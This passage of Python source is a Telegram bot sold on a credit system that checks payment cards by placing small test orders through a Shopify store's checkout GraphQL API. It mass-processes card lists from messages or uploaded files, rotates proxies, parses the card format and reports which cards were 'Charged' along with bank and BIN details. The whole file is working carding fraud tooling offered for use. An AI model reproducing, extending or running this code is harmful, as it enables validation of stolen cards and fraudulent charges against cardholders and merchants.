__typename}}recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}lineAmount{__typename amount currencyCode}parentRelationship{parent{stableId lineAllocations{stableId __typename}__typename}__typename}__typename}__typename}tax{totalTaxAmountV2{__typename amount currencyCode}totalDutyAmount{amount currencyCode __typename}totalTaxAndDutyAmount{amount currencyCode __typename}totalAmountIncludedInTarget{amount currencyCode __typename}__typename}discounts{lines{...PurchaseOrderDiscountLineFragment __typename}__typename}legacyRepresentProductsAsFees totalSavings{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}legacySubtotalBeforeTaxesShippingAndFees{amount currencyCode __typename}legacyAggregatedMerchandiseTermsAsFees{title description total{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}landedCostDetails{incotermInformation{incoterm reason __typename}__typename}optionalDuties{buyerRefusesDuties refuseDutiesPermitted __typename}dutiesIncluded tip{tipLines{amount{amount currencyCode __typename}__typename}__typename}hasOnlyDeferredShipping note{customAttributes{key value __typename}message __typename}shopPayArtifact{optIn{vaultPhone __typename}__typename}recurringTotals{fixedPrice{amount currencyCode __typename}fixedPriceCount interval intervalCount recurringPrice{amount currencyCode __typename}title __typename}checkoutTotalBeforeTaxesAndShipping{__typename amount currencyCode}checkoutTotal{__typename amount currencyCode}checkoutTotalTaxes{__typename amount currencyCode}subtotalBeforeReductions{__typename amount currencyCode}subtotalAfterMerchandiseDiscounts{__typename amount currencyCode}deferredTotal{amount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}dueAt subtotalAmount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}taxes{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}__typename}metafields{key namespace value valueType:type __typename}}fragment ProductVariantSnapshotMerchandiseDetails on ProductVariantSnapshot{variantId options{name value __typename}productTitle title productUrl untranslatedTitle untranslatedSubtitle sellingPlan{name id digest deliveriesPerBillingCycle prepaid subscriptionDetails{billingInterval billingIntervalCount billingMaxCycles deliveryInterval deliveryIntervalCount __typename}__typename}deferredAmount{amount currencyCode __typename}digest giftCard image{altText url one:url(transform:{maxWidth:64,maxHeight:64})two:url(transform:{maxWidth:128,maxHeight:128})four:url(transform:{maxWidth:256,maxHeight:256})__typename}price{amount currencyCode __typename}productId productType properties{...MerchandiseProperties __typename}requiresShipping sku taxCode taxable vendor weight{unit value __typename}__typename}fragment MerchandiseProperties on MerchandiseProperty{name value{...on MerchandisePropertyValueString{string:value __typename}...on MerchandisePropertyValueInt{int:value __typename}...on MerchandisePropertyValueFloat{float:value __typename}...on MerchandisePropertyValueBoolean{boolean:value __typename}...on MerchandisePropertyValueJson{json:value __typename}__typename}visible __typename}fragment DiscountDetailsFragment on Discount{...on CustomDiscount{title description presentationLevel allocationMethod targetSelection targetType signature signatureUuid type value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}...on CodeDiscount{title code presentationLevel allocationMethod message targetSelection targetType value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}...on DiscountCodeTrigger{code __typename}...on AutomaticDiscount{presentationLevel title allocationMethod message targetSelection targetType value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}__typename}fragment PurchaseOrderBundleLineComponent on PurchaseOrderBundleLineComponent{stableId merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderDiscountLineFragment on PurchaseOrderDiscountLine{discount{...DiscountDetailsFragment __typename}lineAmount{amount currencyCode __typename}deliveryAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}merchandiseAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}__typename}fragment CompletedRemoteCheckouts on CompletedRemoteCheckout{...on SubmittedRemoteCheckout{shopId checkoutSessionToken processedRemoteReceipt:remoteReceipt{id orderIdentity{buyerIdentifier id __typename}orderStatusPageUrl remotePurchaseOrder{merchandise{merchandiseLines{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{title productTitle image{altText url(transform:{maxWidth:64,maxHeight:64})__typename}price{amount currencyCode __typename}__typename}__typename}__typename}__typename}checkoutTotal{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}tax{totalTaxAmountV2{amount currencyCode __typename}totalDutyAmount{amount currencyCode __typename}totalTaxAndDutyAmount{amount currencyCode __typename}totalAmountIncludedInTarget{amount currencyCode __typename}__typename}payment{paymentLines{amount{amount currencyCode __typename}__typename}__typename}delivery{deliveryLines{groupType availableOn deliveryStrategy{handle title methodType __typename}lineAmount{amount currencyCode __typename}targetMerchandise{...on PurchaseOrderMerchandiseLine{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{productTitle digest requiresShipping __typename}__typename}__typename}__typename}__typename}__typename}__typename}__typename}__typename}...on FailedRemoteCheckout{shopId checkoutSessionToken recoveryUrl negotiatedProposal{merchandise{...on FilledMerchandiseTerms{merchandiseLines{stableId merchandise{...on ProductVariantMerchandise{title subtitle image{altText url(transform:{maxWidth:64,maxHeight:64})__typename}__typename}...on ContextualizedProductVariantMerchandise{title subtitle image{altText url(transform:{maxWidth:64,maxHeight:64})__typename}__typename}__typename}quantity{...on ProposalMerchandiseQuantityByItem{items{...on IntValueConstraint{value __typename}__typename}__typename}__typename}totalAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}runningTotal{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}checkoutTotal{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}subtotalBeforeTaxesAndShipping{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}tax{...on FilledTaxTerms{totalTaxAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}totalTaxAndDutyAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}totalAmountIncludedInTarget{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}...on PendingTerms{pollDelay __typename}...on UnavailableTerms{__typename}__typename}__typename}failedRemoteReceipt:remoteReceipt{remotePurchaseOrder{merchandise{merchandiseLines{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{title productTitle image{altText url(transform:{maxWidth:64,maxHeight:64})__typename}price{amount currencyCode __typename}__typename}__typename}__typename}__typename}checkoutTotal{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}tax{totalTaxAmountV2{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}',
        'variables': {
            'receiptId': rid,
            'sessionToken': x,
        },
        'operationName': 'PollForReceipt',
    }
    
    status = "Declined!❌"
    resp_msg = "Processing Failed!"
    
    max_retries = 5
    order_details = {}
    
    for attempt in range(max_retries):
        random_delay(0.3, 0.6)  # Minimal delay between polls
        final_response = session.post('https://mycomputerismycanvas.com/checkouts/unstable/graphql', 
                                      params=params, 
                                      headers=headers, 
                                      json=json_data, 
                                      proxies=proxy if proxy else None)
        final_text = final_response.text
        
        print(f"\n=== Poll Attempt {attempt + 1} DEBUG ===")
        print(f"Status Code: {final_response.status_code}")
        print(f"Response Length: {len(final_text)} chars")
        print(f"Response Snippet: {final_text[:300]}...")
        
        if "thank" in final_text.lower() or '"__typename":"ProcessedReceipt"' in final_text:
            status = "Charged🔥"
            resp_msg = "ORDER_PLACED"
            
            print(f"\n🔥 ORDER SUCCESSFUL! 🔥")
            print(f"Full Response: {final_text[:1000]}...")
            
            try:
                response_json = json.loads(final_text)
                receipt_data = response_json.get('data', {}).get('receipt', {})
                
                order_id = receipt_data.get('id', 'N/A')
                redirect_url = receipt_data.get('redirectUrl', 'N/A')
                confirmation_url = receipt_data.get('confirmationPage', {}).get('url', 'N/A')
                order_status_url = receipt_data.get('orderStatusPageUrl', 'N/A')
                
                order_details = {
                    'order_id': order_id,
                    'redirect_url': redirect_url,
                    'confirmation_url': confirmation_url,
                    'order_status_url': order_status_url
                }
                
                print(f"Order ID: {order_id}")
                print(f"Redirect URL: {redirect_url}")
                print(f"Confirmation URL: {confirmation_url}")
                print(f"Order Status URL: {order_status_url}")
                
            except Exception as e:
                print(f"Error parsing order details: {e}")
            break
        elif "actionrequiredreceipt" in final_text.lower():
            status = "Declined!❌"
            resp_msg = "3D_SECURE_REQUIRED"
            print(f"\n❌ 3D Secure Required")
            print(f"Response: {final_text[:500]}...")
            break
        elif "processingreceipt" in final_text.lower() or "waitingreceipt" in final_text.lower():
            print("⏳ Still processing...")
            time.sleep(0.5)  # Minimal wait during processing
            continue
        else:
            # Try to extract error code
            error_code = find_between(final_text, '"code":"', '"').lower()
            print(f"\n❌ Payment Failed")
            print(f"Error Code: {error_code}")
            print(f"Response: {final_text[:500]}...")
            
            if "fraud" in error_code or "buyerproposal" in final_text.lower():
                resp_msg = "FRAUD_SUSPECTED"
            elif "insufficient_funds" in error_code:
                resp_msg = "INSUFFICIENT_FUNDS"
            else:
                resp_msg = "CARD_DECLINED"
            break
            
    elapsed_time = time.time() - start_time
    print(f"\n=== CHECK COMPLETED ===")
    print(f"Time: {elapsed_time:.2f}s")
    print(f"Status: {resp_msg}")
    print(f"========================\n")

    # Get BIN info
    bin_number = n[:6]
    bin_info = get_bin_info(bin_number)
    
    result = {
        'full_card': full_card, 
        'status': status, 
        'resp_msg': resp_msg,
        'username': username, 
        'dev': 'T R U S T E D',
        'dev_emoji': '👑',
        'order_details': order_details,
        'elapsed_time': f"{elapsed_time:.2f}s",
        'bin': bin_number,
        'bin_info': bin_info
    }
    return result

# The rest of the bot handlers remain the same...
@bot.message_handler(commands=['start'])
def start(message):
    user_id = message.from_user.id
    username = message.from_user.username or "USER"
    add_user(user_id, username)
    
    credits = get_user_credits(user_id)
    
    start_text = f"""👑 T R U ST E D  X  CHECKER 👑

💳 **Your Credits:** {credits}

**How to use:**
- Send cards directly in a message.
- Upload a `.txt` file with one card per line.

**Available Commands:**
━━━━━━━━━━━━━
`/sh card` - Check single card (1 credit)
`/msh cards` - Check multiple cards
`/credits` - View your credits
`/redeem CODE` - Redeem gift code
`/addproxy ip:port:user:pass`
`/removeproxies` - Clear all proxies
`/myproxies` - View current proxies
`/sort cards` - Format and remove duplicates
━━━━━━━━━━━━━
⚡ GATE - 5$ SHOPIFY (Speed Optimized)
👑 Dev: T R U S T E D
"""
    bot.reply_to(message, start_text, parse_mode='Markdown')

@bot.message_handler(commands=['sort'])
def sort_cards(message):
    try:
        args = message.text.split(maxsplit=1)
        if len(args) < 2:
            bot.reply_to(message, "Please provide text to extract cards from.\nUsage: /sort [text containing cards]")
            return
            
        text_to_sort = args[1]
        pattern = r'(\d{15,16})[^\d]*(\d{1,2})[^\d]*(\d{2,4})[^\d]*(\d{3,4})'
        found_cards = re.findall(pattern, text_to_sort)
        
        if not found_cards:
            bot.reply_to(message, "No valid cards found in the provided text.")
            return
            
        unique_formatted_cards = set()
        for card_tuple in found_cards:
            card_num, month, year_raw, cvv = card_tuple
            
            if len(year_raw) == 4 and year_raw.startswith("20"):
                year = year_raw[2:]
            else:
                year = year_raw.zfill(2)[-2:]
            
            month_formatted = month.zfill(2)
            formatted_card = f"{card_num}|{month_formatted}|{year}|{cvv}"
            unique_formatted_cards.add(formatted_card)
            
        output_text = "\n".join(sorted(list(unique_formatted_cards)))
        
        if output_text:
            bot.reply_to(message, f"```\n{output_text}\n```", parse_mode='Markdown')
        else:
            bot.reply_to(message, "No valid cards were found after formatting.")

    except Exception as e:
        print(f"An error occurred in /sort command: {e}")
        bot.reply_to(message, "An error occurred while trying to sort the cards.")

@bot.message_handler(commands=['sh'])
def check_card(message):
    user_id = message.from_user.id
    username = message.from_user.username or "USER"
    
    # Check if user exists
    add_user(user_id, username)
    
    # Check credits
    credits = get_user_credits(user_id)
    if credits < 1:
        bot.reply_to(message, "❌ Insufficient credits! You need at least 1 credit to check a card.\n\nUse /redeem to redeem a gift code.")
        return
    
    try:
        card_details = message.text.split(maxsplit=1)[1]
    except IndexError:
        bot.reply_to(message, "Invalid format. Use /sh cardnumber|mm|yy|cvc")
        return
    
    # Deduct credit
    deduct_credit(user_id)
    
    sent_msg = bot.reply_to(message, "⏳ Checking your card, please wait...")
    result = sh(card_details, username)

    if isinstance(result, str):
        response_text = f"Error: {result} ❌"
    else:
        # Format status
        if "Charged" in result['status']:
            status_emoji = "𝗖𝗵𝗮𝗿𝗴𝗲𝗱 💎"
            response_format = f"⤿{result['resp_msg']}⤾"
        else:
            status_emoji = result['status']
            response_format = result['resp_msg']
        
        bin_info = result['bin_info']
        remaining_credits = get_user_credits(user_id)
        
        response_text = f"""#Shopify_Charge | T R U S T [/sh]
━━━━━━━━━━━━━
[ϟ] Card: {result['full_card']}
[ϟ] Gateway: Shopify 5$
[ϟ] Status: {status_emoji}
[ϟ] Response: {response_format}
━━━━━━━━━━━━━
[ϟ] Bin: {result['bin']}
[ϟ] Info: {bin_info['scheme']} - {bin_info['type']} - PERSONAL
[ϟ] Bank: {bin_info['bank']}
[ϟ] Country: {bin_info['country']} - [{bin_info['emoji']}]
━━━━━━━━━━━━━
[ϟ] Checked By: @{result['username']} [ 💎 PREMIUM ]
[⌥] Dev: {result['dev']} - {result['dev_emoji']}
━━━━━━━━━━━━━
[ϟ] Time: [{result['elapsed_time']}] | Credits: [{remaining_credits}] | Status: [Live 🌥]"""
    
    try:
        bot.edit_message_text(response_text, chat_id=sent_msg.chat.id, message_id=sent_msg.message_id)
    except Exception as e:
        print(f"Could not edit message: {e}")
        bot.reply_to(message, response_text)

def process_card_list(message, cards, username):
    user_id = message.from_user.id
    
    if not cards:
        bot.reply_to(message, "No valid cards found to check.")
        return

    total_cards = len(cards)
    if total_cards > 1000:
        bot.reply_to(message, f"Too many cards. Please provide a maximum of 1000 cards. You provided {total_cards}.")
        return
    
    # Check if user has enough credits
    credits = get_user_credits(user_id)
    if credits < total_cards:
        bot.reply_to(message, f"❌ Insufficient credits! You have {credits} credits but need {total_cards} credits to check all cards.")
        return
    
    # Start timing
    bulk_start_time = time.time()
    
    # Check if using proxy
    proxy_info = ""
    if proxy_list:
        proxy = get_random_proxy()
        if proxy:
            proxy_host = proxy['http'].split('@')[-1]
            is_working, proxy_ms = test_proxy(proxy)
            if is_working:
                proxy_info = f"🔒 Proxy: `{proxy_host}` ({proxy_ms}ms)"
            else:
                proxy_info = f"⚠️ Proxy: `{proxy_host}` (Not responding)"
    
    start_msg = f"Starting check... Found {total_cards} cards to process. ⚪️"
    if proxy_info:
        start_msg += f"\n{proxy_info}"
    
    bot.reply_to(message, start_msg, parse_mode='Markdown')
    
    # Track results
    successful = 0
    declined = 0
    errors = 0
    
    for i, card_details in enumerate(cards):
        # Deduct credit for each check
        deduct_credit(user_id)
        
        # Minimal delay between mass checks
        if i > 0:
            random_delay(1, 2)
        
        result_text = ""
        try:
            result = sh(card_details, username)

            if isinstance(result, str):
                card_to_display = card_details
                response_msg = f"Error: {result}"
                errors += 1
            else:
                card_to_display = result['full_card']
                response_msg = result['resp_msg']
                
                # Track results
                if "CHARGED" in result['status'] or "ORDER_PLACED" in response_msg:
                    successful += 1
                elif "DECLINED" in result['status']:
                    declined += 1
                else:
                    errors += 1

            safe_card = card_to_display.replace('_', r'\_').replace('*', r'\*').replace('`', r'\`')
            result_text = f"Card: `{safe_card}`\nResponse: *{response_msg}*"

        except Exception as e:
            print(f"Error processing card {card_details}: {e}")
            safe_card = card_details.replace('_', r'\_').replace('*', r'\*').replace('`', r'\`')
            result_text = f"Card: `{safe_card}`\nResponse: *Processing Error ❗️*"
            errors += 1

        bot.send_message(message.chat.id, result_text, parse_mode='Markdown')
    
    # Calculate total time
    total_time = time.time() - bulk_start_time
    avg_time = total_time / total_cards
    
    remaining_credits = get_user_credits(user_id)
    
    # Build completion message
    completion_msg = f"""✅ **Check Completed!**
━━━━━━━━━━━━━
📊 **Statistics:**
• Total Cards: {total_cards}
• Charged: {successful} 🔥
• Declined: {declined} ❌
• Errors: {errors} ⚠️

⏱️ **Timing:**
• Total Time: {total_time:.2f}s
• Avg per Card: {avg_time:.2f}s
• Speed: {total_cards/total_time*60:.1f} cards/min

💳 **Credits:**
• Remaining: {remaining_credits}
"""
    
    if proxy_info:
        completion_msg += f"\n{proxy_info}"
    
    completion_msg += "\n━━━━━━━━━━━━━\n👑 Dev: T R U S T"
    
    bot.send_message(message.chat.id, completion_msg, parse_mode='Markdown')

@bot.message_handler(commands=['msh'])
def mass_check_cards(message):
    try:
        args = message.text.split(maxsplit=1)
        if len(args) < 2:
            bot.reply_to(message, "Invalid format. Use /msh followed by a list of cards.")
            return
            
        card_list_raw = args[1]
        cards = [card.strip() for card in re.split(r'[\n\s]+', card_list_raw) if card.strip()]
        username = message.from_user.username or "USER"
        
        process_card_list(message, cards, username)

    except Exception as e:
        print(f"An unexpected error occurred in /mass command: {e}")
        bot.reply_to(message, "An unexpected error occurred. Please check the logs.")

@bot.message_handler(content_types=['document'])
def handle_document_upload(message):
    try:
        doc = message.document
        if not doc.file_name.lower().endswith('.txt'):
            bot.reply_to(message, "Invalid file type. Please upload a `.txt` file. ❌")
            return

        file_info = bot.get_file(doc.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        file_content = downloaded_file.decode('utf-8', errors='ignore')
        cards = [line.strip() for line in file_content.splitlines() if line.strip()]
        username = message.from_user.username or "USER"

        process_card_list(message, cards, username)

    except Exception as e:
        print(f"Error handling document: {e}")
        bot.reply_to(message, "An error occurred while processing the file.")

def test_proxy(proxy_dict):
    """Test proxy by making a request and return response time in ms"""
    try:
        test_url = "https://mycomputerismycanvas.com"
        start_time = time.time()
        response = requests.get(test_url, proxies=proxy_dict, timeout=10)
        elapsed_ms = int((time.time() - start_time) * 1000)
        
        if response.status_code == 200:
            return True, elapsed_ms
        else:
            return False, 0
    except Exception as e:
        return False, 0

@bot.message_handler(commands=['addproxy'])
def add_proxy(message):
    global proxy_list
    try:
        proxy_string = message.text.split(maxsplit=1)[1]
        
        parts = proxy_string.split(':')
        if len(parts) != 4:
            bot.reply_to(message, "Invalid proxy format. ❌\nPlease use: `/addproxy ip:port:user:pass`", parse_mode='Markdown')
            return

        ip, port, user, password = parts
        proxy_url = f"http://{user}:{password}@{ip}:{port}"
        
        new_proxy = {
            "http": proxy_url,
            "https": proxy_url
        }
        
        # Send testing message
        testing_msg = bot.reply_to(message, f"🔍 Testing proxy: `{ip}:{port}`\nPlease wait...", parse_mode='Markdown')
        
        # Test the proxy
        is_working, response_time = test_proxy(new_proxy)
        
        if is_working:
            proxy_list.append(new_proxy)
            bot.edit_message_text(
                f"✅ Proxy added successfully!\n\n"
                f"📍 Proxy: `{ip}:{port}`\n"
                f"⚡ Response Time: `{response_time}ms`\n"
                f"📊 Total Proxies: `{len(proxy_list)}`",
                chat_id=testing_msg.chat.id,
                message_id=testing_msg.message_id,
                parse_mode='Markdown'
            )
        else:
            bot.edit_message_text(
                f"❌ Proxy test failed!\n\n"
                f"📍 Proxy: `{ip}:{port}`\n"
                f"⚠️ Status: Not working or timeout\n"
                f"💡 Please check your proxy credentials and try again.",
                chat_id=testing_msg.chat.id,
                message_id=testing_msg.message_id,
                parse_mode='Markdown'
            )

    except IndexError:
        bot.reply_to(message, "Please provide a proxy. ❌\nUsage: `/addproxy ip:port:user:pass`", parse_mode='Markdown')
    except Exception as e:
        bot.reply_to(message, f"An error occurred while adding the proxy: {e}")

@bot.message_handler(commands=['removeproxies'])
def remove_proxies(message):
    global proxy_list
    proxy_list.clear()
    bot.reply_to(message, "All proxies have been successfully removed. ✅")

@bot.message_handler(commands=['myproxies'])
def my_proxies(message):
    if proxy_list:
        testing_msg = bot.reply_to(message, "🔍 Testing all proxies...\nPlease wait...")
        
        proxy_status = []
        for idx, proxy in enumerate(proxy_list, 1):
            host = proxy['http'].split('@')[-1]
            is_working, response_time = test_proxy(proxy)
            
            if is_working:
                status = f"{idx}. `{host}` - ✅ {response_time}ms"
            else:
                status = f"{idx}. `{host}` - ❌ Not working"
            
            proxy_status.append(status)
        
        proxy_info = "\n".join(proxy_status)
        bot.edit_message_text(
            f"📊 **Current Proxies ({len(proxy_list)})**\n\n{proxy_info}",
            chat_id=testing_msg.chat.id,
            message_id=testing_msg.message_id,
            parse_mode='Markdown'
        )
    else:
        bot.reply_to(message, "No proxies are currently set. ℹ️")

@bot.message_handler(commands=['credits'])
def check_credits(message):
    user_id = message.from_user.id
    username = message.from_user.username or "USER"
    add_user(user_id, username)
    
    data = load_data()
    user_id_str = str(user_id)
    
    if user_id_str in data['users']:
        user = data['users'][user_id_str]
        credits = user.get('credits', 0)
        total_checks = user.get('total_checks', 0)
        bot.reply_to(message, f"💳 **Your Account**\n\n💰 Credits: {credits}\n📊 Total Checks: {total_checks}\n\nUse /redeem to add more credits!", parse_mode='Markdown')
    else:
        bot.reply_to(message, "💳 Credits: 0\n📊 Total Checks: 0\n\nUse /redeem to add credits!", parse_mode='Markdown')

@bot.message_handler(commands=['redeem'])
def redeem_code(message):
    user_id = message.from_user.id
    username = message.from_user.username or "USER"
    add_user(user_id, username)
    
    try:
        code = message.text.split(maxsplit=1)[1].strip().upper()
    except IndexError:
        bot.reply_to(message, "❌ Invalid format. Use: /redeem CODE")
        return
    
    success, result = redeem_gift_code(code, user_id)
    
    if success:
        new_credits = get_user_credits(user_id)
        bot.reply_to(message, f"✅ Gift code redeemed successfully!\n\n💰 Added: {result} credits\n💳 Total Credits: {new_credits}")
    else:
        bot.reply_to(message, f"❌ {result}")

# Admin commands
@bot.message_handler(commands=['gift'])
def generate_gift(message):
    user_id = message.from_user.id
    
    if user_id != ADMIN_CHAT_ID:
        bot.reply_to(message, "❌ You are not authorized to use this command.")
        return
    
    try:
        args = message.text.split()
        if len(args) < 2:
            bot.reply_to(message, "❌ Invalid format. Use: /gift <credits>\nExample: /gift 100")
            return
        
        credits = int(args[1])
        
        if credits <= 0:
            bot.reply_to(message, "❌ Credits must be a positive number.")
            return
        
        code = generate_gift_code(credits, user_id)
        bot.reply_to(message, f"✅ Gift code generated successfully!\n\n🎁 Code: `{code}`\n💰 Credits: {credits}\n\nShare this code with users to redeem.", parse_mode='Markdown')
        
    except ValueError:
        bot.reply_to(message, "❌ Invalid credits amount. Please provide a valid number.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error generating gift code: {e}")

@bot.message_handler(commands=['addcredits'])
def add_credits_admin(message):
    user_id = message.from_user.id
    
    if user_id != ADMIN_CHAT_ID:
        bot.reply_to(message, "❌ You are not authorized to use this command.")
        return
    
    try:
        args = message.text.split()
        if len(args) < 3:
            bot.reply_to(message, "❌ Invalid format. Use: /addcredits <user_id> <credits>\nExample: /addcredits 123456789 100")
            return
        
        target_user_id = int(args[1])
        credits = int(args[2])
        
        if credits <= 0:
            bot.reply_to(message, "❌ Credits must be a positive number.")
            return
        
        add_credits(target_user_id, credits)
        new_balance = get_user_credits(target_user_id)
        bot.reply_to(message, f"✅ Credits added successfully!\n\n👤 User ID: {target_user_id}\n💰 Added: {credits} credits\n💳 New Balance: {new_balance}")
        
    except ValueError:
        bot.reply_to(message, "❌ Invalid input. Please provide valid numbers.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error adding credits: {e}")

@bot.message_handler(commands=['stats'])
def show_stats(message):
    user_id = message.from_user.id
    
    if user_id != ADMIN_CHAT_ID:
        bot.reply_to(message, "❌ You are not authorized to use this command.")
        return
    
    try:
        data = load_data()
        
        total_users = len(data['users'])
        total_checks = sum(user.get('total_checks', 0) for user in data['users'].values())
        unused_codes = sum(1 for code in data['gift_codes'].values() if not code['is_used'])
        used_codes = sum(1 for code in data['gift_codes'].values() if code['is_used'])
        
        stats_text = f"""📊 **Bot Statistics**
━━━━━━━━━━━━━
👥 Total Users: {total_users}
✅ Total Checks: {total_checks}
🎁 Active Gift Codes: {unused_codes}
🎫 Redeemed Codes: {used_codes}
━━━━━━━━━━━━━
👑 Admin: T R U S T E D
"""
        bot.reply_to(message, stats_text, parse_mode='Markdown')
        
    except Exception as e:
        bot.reply_to(message, f"❌ Error fetching stats: {e}")

if __name__ == '__main__':
    print("Starting CHECKER Bot...")
    
    # Suppress telebot logging
    logging.getLogger('telebot').setLevel(logging.CRITICAL)
    
    max_retries = 3
    retry_count = 0
    
    while retry_count < max_retries:
        try:
            print(f"Bot is now online and ready! 🔥")
            bot.infinity_polling(timeout=10, long_polling_timeout=5, skip_pending=True)
            break
        except KeyboardInterrupt:
            print("Bot stopped by user ✋")
            break
        except Exception as e:
            error_msg = str(e)
            if "409" in error_msg:
                retry_count += 1
                if retry_count < max_retries:
                    print(f"Conflict detected. Retrying... ({retry_count}/{max_retries}) ⏳")
                    time.sleep(3)
                else:
                    print("Multiple bot instances detected. Please manually stop other bots first. ❌")
                    break
            elif "Network" in error_msg or "Connection" in error_msg:
                print("Network issue detected. Retrying in 5 seconds... 🌐")
                time.sleep(5)
                continue
            else:
                print(f"Bot error: {error_msg[:80]}... ❌")
                break
    
    print("Bot session ended.")